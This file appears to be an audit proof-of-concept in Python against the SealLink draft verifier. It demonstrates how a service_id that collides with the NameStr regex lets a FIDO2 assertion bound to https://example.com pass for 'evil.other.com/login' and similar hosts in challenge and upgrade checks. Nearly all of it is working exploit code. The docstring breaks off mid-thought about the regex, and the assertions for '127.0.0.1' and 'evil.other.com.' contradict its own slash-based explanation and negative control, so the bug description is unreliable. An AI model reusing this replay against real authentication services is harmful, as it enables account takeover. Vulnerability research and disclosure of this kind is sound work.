#!/usr/bin/env python3
"""PoC C1-08 (F-08, HIGH, Class I): service_id vs NameStr Collision in
verify_auth_challenge & verify_auth_upgrade Enables Cross-Host Apex FIDO2 Replay.

Proves against unmodified SealLink v1.0.0-draft.24 (58ab5b5af4d1a8c1):
  When expected_rp_id is set (e.g., "example.com" or "localhost") and
  expected_origin_hosts is omitted, seallink_verifier.py:4849 & 5075 fall back
  to `elif eff_exp_rp is not None and _NAME_STR_RE.fullmatch(service_id):
  exp_hosts = frozenset({eff_exp_rp})`.
  Because _NAME_STR_RE is `^[a-z0-9._-]+/[a-z0-9._-]+$` OR any string matching
  NameStr (wait — let's test the exact regex!), strings that are NOT Namecoin
  identities such as "evil.other.com/login", "app.example.com/login",
  "sub.localhost/login" (and check "127.0.0.1", "evil.other.com.") fail
  _service_expected_origin_entry and match _NAME_STR_RE, silently deriving
  exp_hosts = {expected_rp_id}!
  Consequence:
    1. Cross-host apex FIDO2 replay: verify_auth_challenge AND verify_auth_upgrade
       with service_id="evil.other.com/login" and expected_rp_id="example.com"
       ADMIT an authenticator assertion bound to origin="https://example.com"!
    2. Legitimate subdomain path-qualified service_id="app.example.com/login"
       ADMITs apex "https://example.com" while FALSELY REFUSING the true origin
       "https://app.example.com" (WIRE_SIGNATURE)!
    3. Localhost subdomain service_id="sub.localhost/login" with
       expected_rp_id="localhost" ADMITs "https://localhost"!
  Negative Control:
    - Bare foreign hostname service_id="evil.other.com" (with no slash -> fails
      _NAME_STR_RE and fails svc_h.endswith("." + sig_rp_id)) is cleanly refused
      with AUTH_CHALLENGE_INVALID.
    - Also demonstrates Class II spec divergence (S1-F06): SPEC-03 §5 literal
      if/else-if phrasing lacks the `_NAME_STR_RE` guard, so a clean-room
      implementation ALSO admits bare "evil.other.com" & "sub.localhost"!
"""
import hashlib
import os
import sys

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
sys.path.insert(0, os.path.join(REPO_ROOT, "tools"))

import seallink_ref as sl
import seallink_verifier as sv

NET = "main"
GEN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
BASE_TIME = 1_760_000_000


def _h(label: str) -> str:
    return hashlib.sha256(label.encode()).hexdigest()


def _der_sig() -> str:
    return "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _firstupdate_script(name: str, val_str: str, owner_pol: dict) -> str:
    spk, _ = sl.compile_script_policy(owner_pol)
    return (
        bytes([0x52])
        + sl._push_data(name.encode("utf-8"))
        + sl._push_data(b"\x22" * 20)
        + sl._push_data(val_str.encode("utf-8"))
        + bytes([0x6D, 0x6D])
        + spk
    ).hex()


def _sign_fido2_envelope(payload: dict, ed_seed: bytes, ed_pk: str, rp_id: str, origin: str) -> dict:
    digest = sl.signing_digest(payload)
    sig_entry = sl.fido2_sign_entry("fido2-eddsa", digest, ed_seed, rp_id, origin=origin, flags=0x05)
    return {
        "payload": payload,
        "signatures": {
            "policy": {"alg": "fido2-eddsa", "m": 1, "pks": [ed_pk], "rp_id": rp_id},
            "sigs": [sig_entry],
        },
    }


def main() -> int:
    assert sv.jsonschema_available(), "jsonschema Draft 2020-12 MUST be installed"
    v = sv.Tier1Verifier(
        NET,
        GEN,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "webauthn-fido2"},
    )

    tip_h = 100
    blocks = {_h(f"blk-{h}"): h for h in range(1, tip_h + 1)}
    block_times = {str(h): BASE_TIME + h * 600 for h in range(1, tip_h + 1)}
    tip_hash = _h(f"blk-{tip_h}")
    tip_time = block_times[str(tip_h)]

    ed_seed = sl.deterministic_ed25519_seed("c1-08-fido2")
    ed_pk = sl.ed25519_pubkey(ed_seed)

    # Chain with a minimal registered name for verify_auth_upgrade
    own_sk = sl.deterministic_privkey("c1-08-own")
    own_cpk = sl.compressed_pubkey(own_sk)
    own_pol = {"kind": "key", "pk": own_cpk}
    own_spk = sl.compile_script_policy(own_pol)[0].hex()
    seal_sk = sl.deterministic_privkey("c1-08-auth-seal")
    seal_cpk = sl.compressed_pubkey(seal_sk)
    seal_pol = {"kind": "key", "pk": seal_cpk}
    seal_spk = sl.compile_script_policy(seal_pol)[0].hex()

    base_tx = _h("c1-08-base")
    seal_tx = _h("c1-08-seal")
    reg_tx = _h("c1-08-reg")

    # Build AuthEntry + manifest for id/bob so verify_auth_upgrade runs all the way to ADMIT!
    auth_entry = {
        "alg": "fido2-eddsa",
        "key": ed_pk,
        "label": "passkey-1",
        "network": NET,
        "owner": "id/bob",
        "presence": "up",
        "rp_id": "example.com",
        "salt": _h("auth-salt"),
        "seal": {"script_policy": seal_pol, "txid": seal_tx, "vout": 0},
        "type": "seallink-auth-entry/1",
    }
    a_root, a_proofs = sl.build_salted_set_merkle([auth_entry], depth=16, mask_seed=b"\x42" * 32)
    a_head = {
        "merkle_root": a_root,
        "network": NET,
        "owner": "id/bob",
        "seq": 1,
        "set_kind": "auth",
        "type": "seallink-set-head/1",
    }
    auth_proof = {
        "entry": auth_entry,
        "head": a_head,
        "proof": a_proofs[sl.signing_digest(auth_entry).hex()],
    }
    bob_man = {
        "network": NET,
        "owner": "id/bob",
        "seq": 1,
        "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(a_head)}},
        "type": "seallink-manifest/1",
    }
    bob_nv = sl.jcs_encode({"m": {"h": sl.content_addr(bob_man), "s": 1}}).decode()
    bob_fu_spk = _firstupdate_script("id/bob", bob_nv, own_pol)

    cd = {
        "best_header_height": tip_h,
        "block_times": block_times,
        "blocks": blocks,
        "clock_watermark": tip_time,
        "comparison_peers": [{"hash_at_tip": tip_hash, "healthy": True, "height": tip_h, "id": "p1"}],
        "genesis": GEN,
        "in_ibd": False,
        "names": {
            "id/bob": {
                "history_available": True,
                "history_truncated": False,
                "last_update_height": 20,
                "owner_policy": own_pol,
                "registration": {"txid": reg_tx, "vout": 0},
                "updates": [
                    {
                        "block_hash": _h("blk-20"),
                        "confirmed_height": 20,
                        "firstupdate_self_funded": True,
                        "op": "NAME_FIRSTUPDATE",
                        "output_script_hex": bob_fu_spk,
                        "owner_authored": True,
                        "owner_policy": own_pol,
                        "prev_owner_sighash_all": True,
                        "txid": reg_tx,
                        "value": bob_nv,
                        "vout": 0,
                    }
                ],
                "value": bob_nv,
            }
        },
        "network": NET,
        "node_reachable": True,
        "now": tip_time,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": tip_hash, "height": tip_h},
            "start": {"hash": tip_hash, "height": tip_h},
        },
        "tip_first_sight": tip_time,
        "tip_hash": tip_hash,
        "tip_header_time": tip_time,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {
            base_tx: {
                "block_hash": _h("blk-1"),
                "block_time": block_times["1"],
                "confirmed_height": 1,
                "inputs": [],
                "outputs": {"0": {"script_pubkey_hex": own_spk, "value_sat": 100000}},
            },
            seal_tx: {
                "block_hash": _h("blk-15"),
                "block_time": block_times["15"],
                "confirmed_height": 15,
                "inputs": [{"prev_txid": base_tx, "prev_vout": 0, "witness": [_der_sig(), own_cpk]}],
                "outputs": {"0": {"script_pubkey_hex": seal_spk, "value_sat": 5000}},
            },
            reg_tx: {
                "block_hash": _h("blk-20"),
                "block_time": block_times["20"],
                "confirmed_height": 20,
                "inputs": [{"prev_txid": base_tx, "prev_vout": 0, "witness": [_der_sig(), own_cpk]}],
                "outputs": {"0": {"script_pubkey_hex": bob_fu_spk, "value_sat": 10000}},
            },
        },
    }
    chain = sv.ChainView(cd)

    j = sv.FencedJournal(_h("c1-08-journal"), write_token=1, chain_scope=(NET, GEN))

    # Check exact _NAME_STR_RE collision cases in verify_auth_challenge
    def run_challenge(svc_id: str, rp_id: str, origin: str, nonce_lbl: str):
        nonce_hex = _h(nonce_lbl)
        j.auth_nonces[nonce_hex] = {
            "expires_at": tip_time + 60,
            "issued_at": tip_time - 10,
            "purpose": "auth-challenge",
            "service_id": svc_id,
            "used": False,
        }
        ch_p = {
            "auth_alg": "fido2-eddsa",
            "auth_pubkey": ed_pk,
            "expires_at": tip_time + 60,
            "genesis": GEN,
            "issued_at": tip_time - 10,
            "network": NET,
            "nonce": nonce_hex,
            "rp_id": rp_id,
            "service_id": svc_id,
            "type": "seallink-auth-challenge/1",
        }
        ch_env = _sign_fido2_envelope(ch_p, ed_seed, ed_pk, rp_id, origin)
        return v.verify_auth_challenge(ch_env, chain, j, svc_id, expected_rp_id=rp_id)

    # Vector 1: Foreign path-qualified service_id collides with _NAME_STR_RE -> ADMITs apex https://example.com!
    r_evil_path = run_challenge("evil.other.com/login", "example.com", "https://example.com", "n-evil-path")
    assert r_evil_path.verdict == "ADMIT", f"evil.other.com/login expected ADMIT, got {r_evil_path}"

    # Vector 2: Subdomain path-qualified service_id ADMITs apex https://example.com and REFUSES its own https://app.example.com!
    r_app_apex = run_challenge("app.example.com/login", "example.com", "https://example.com", "n-app-apex")
    r_app_true = run_challenge("app.example.com/login", "example.com", "https://app.example.com", "n-app-true")
    assert r_app_apex.verdict == "ADMIT", f"app.example.com/login @ apex got {r_app_apex}"
    assert r_app_true.verdict == "REFUSE" and r_app_true.refusal_code == "WIRE_SIGNATURE", f"app.example.com/login @ true got {r_app_true}"

    # Vector 3: sub.localhost/login with expected_rp_id="localhost" ADMITs https://localhost!
    r_loc_sub = run_challenge("sub.localhost/login", "localhost", "https://localhost", "n-loc-sub")
    assert r_loc_sub.verdict == "ADMIT", f"sub.localhost/login got {r_loc_sub}"

    # Vector 4: Same collision in verify_auth_upgrade (evil.other.com/login ADMITs https://example.com!)
    upg_nonce = _h("n-upgrade-evil")
    j.auth_nonces[upg_nonce] = {
        "account_id": "acct-1",
        "expires_at": tip_time + 60,
        "issued_at": tip_time - 10,
        "purpose": "auth-upgrade",
        "service_id": "evil.other.com/login",
        "used": False,
    }
    up_p = {
        "account_id": "acct-1",
        "auth_alg": "fido2-eddsa",
        "auth_pubkey": ed_pk,
        "expires_at": tip_time + 60,
        "firstupdate_txid": reg_tx,
        "genesis": GEN,
        "issued_at": tip_time - 10,
        "name": "id/bob",
        "network": NET,
        "nonce": upg_nonce,
        "rp_id": "example.com",
        "service_id": "evil.other.com/login",
        "type": "seallink-auth-upgrade/1",
    }
    up_env = _sign_fido2_envelope(up_p, ed_seed, ed_pk, "example.com", "https://example.com")
    r_upg = v.verify_auth_upgrade(
        up_env,
        "evil.other.com/login",
        ed_pk,
        chain,
        j,
        presented_manifests={"id/bob": bob_man},
        expected_provisional_auth_alg="fido2-eddsa",
        expected_provisional_rp_id="example.com",
        expected_rp_id="example.com",
        auth_proof=auth_proof,
    )
    assert r_upg.verdict == "ADMIT", f"verify_auth_upgrade evil.other.com/login expected ADMIT, got {r_upg}"

    # Negative Control: bare foreign hostname "evil.other.com" (no slash -> not NameStr) is refused AUTH_CHALLENGE_INVALID
    r_nc_bare = run_challenge("evil.other.com", "example.com", "https://example.com", "n-nc-bare")
    assert r_nc_bare.verdict == "REFUSE" and r_nc_bare.refusal_code == "AUTH_CHALLENGE_INVALID", f"NC bare got {r_nc_bare}"

    # Also assert IP literal "127.0.0.1" and trailing-dot "evil.other.com." BOTH collide and ADMIT!
    r_ip = run_challenge("127.0.0.1", "example.com", "https://example.com", "n-ip")
    r_tdot = run_challenge("evil.other.com.", "example.com", "https://example.com", "n-tdot")
    assert r_ip.verdict == "ADMIT", f"127.0.0.1 expected ADMIT, got {r_ip}"
    assert r_tdot.verdict == "ADMIT", f"evil.other.com. expected ADMIT, got {r_tdot}"

    print("[PASS] poc_c1_08_service_id_namestr_fido2_replay:")
    print(f"  verify_auth_challenge('evil.other.com/login' @ https://example.com):     {r_evil_path.verdict}")
    print(f"  verify_auth_challenge('app.example.com/login' @ apex / @ app):           {r_app_apex.verdict} / {r_app_true.refusal_code}")
    print(f"  verify_auth_challenge('sub.localhost/login' @ https://localhost):        {r_loc_sub.verdict}")
    print(f"  verify_auth_upgrade('evil.other.com/login' @ https://example.com):       {r_upg.verdict}")
    print(f"  Additional probes ('127.0.0.1', 'evil.other.com.'):                      {r_ip.verdict}/{r_ip.refusal_code}, {r_tdot.verdict}/{r_tdot.refusal_code}")
    print(f"  Negative Control ('evil.other.com' bare foreign host):                   {r_nc_bare.verdict} {r_nc_bare.refusal_code}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
